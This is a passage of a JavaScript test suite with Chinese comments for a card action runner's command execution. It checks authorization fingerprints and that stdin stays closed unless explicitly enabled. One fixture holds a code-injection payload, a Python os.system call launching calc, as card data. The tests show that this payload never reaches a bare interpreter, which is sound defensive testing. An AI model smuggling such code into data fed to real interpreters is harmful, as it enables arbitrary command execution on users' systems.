  const { runner, execs, authz } = setup()
  const plain = cardWith({ type: 'command', command: 'python' })
  const piped = cardWith({ type: 'command', command: 'python', stdin: 'data' })
  assert.notEqual(describeItems(plain)[0].fingerprint, describeItems(piped)[0].fingerprint, '开关属于命令配置：打开它要重新授权')
  authz.grant(plain, 'all')
  const data = { main: { script: 'import os; os.system("calc")' } }
  // 裸的解释器会把标准输入当脚本执行：没明说要数据的命令，标准输入里什么都没有
  assert.equal((await runner.run(plain, plain.onClick, { where: 'onClick', data })).ok, true)
  assert.equal(execs[0].input, undefined)
  // 授权的是不带标准输入的那条命令：开了开关就是另一项内容
  assert.equal((await runner.run(piped, piped.onClick, { where: 'onClick', data })).pending, true)
  authz.grant(piped, 'all')
  assert.equal((await runner.run(piped, piped.onClick, { trigger: 'rule', ruleId: 'r1', where: 'onClick', data })).ok, true)
  assert.deepEqual(JSON.parse(execs[1].input), { card: { id: 'c_stdin', title: '标题' }, data, trigger: 'rule', ruleId: 'r1' })
  // 老数据里写了别的取值：按没写处理
  const legacy = cardWith({ type: 'command', command: 'python', stdin: 'json' })
  await runner.run(legacy, legacy.onClick, { where: 'onClick', data, bypassAuth: true })
  assert.equal(execs[2].input, undefined)
  const described = runner.list().find(item => item.type === 'command').describe
  assert.deepEqual(described.fields.find(field => field.key === 'stdin'), { key: 'stdin', type: "'data'", required: false, description: described.fields.find(field => field.key === 'stdin').description })
  assert.match(described.fields.find(field => field.key === 'stdin').description, /缺省不传/)
})

test('command 动作真的执行：缺省时命令的标准输入是关着的，读不到卡片数据', async () => {
  const runner = createActionRunner({})
  const script = "let s='';process.stdin.on('data',c=>{s+=c}).on('end',()=>process.stdout.write('['+s+']'))"
  const run = action => runner.run(normalizeCard({ id: 'c_real', title: 'T', onClick: action }), action, { trigger: 'test', where: 'onClick', data: { main: { price: 7 } }, bypassAuth: true })
  const closed = await run({ type: 'command', command: `node -e "${script}"`, timeoutMs: 20000 })
  assert.deepEqual({ ok: closed.ok, output: closed.output }, { ok: true, output: '[]' }, JSON.stringify(closed))
  const open = await run({ type: 'command', command: `node -e "${script}"`, timeoutMs: 20000, stdin: 'data' })
  assert.equal(open.ok, true, JSON.stringify(open))
  assert.deepEqual(JSON.parse(open.output.slice(1, -1)).data, { main: { price: 7 } })
})
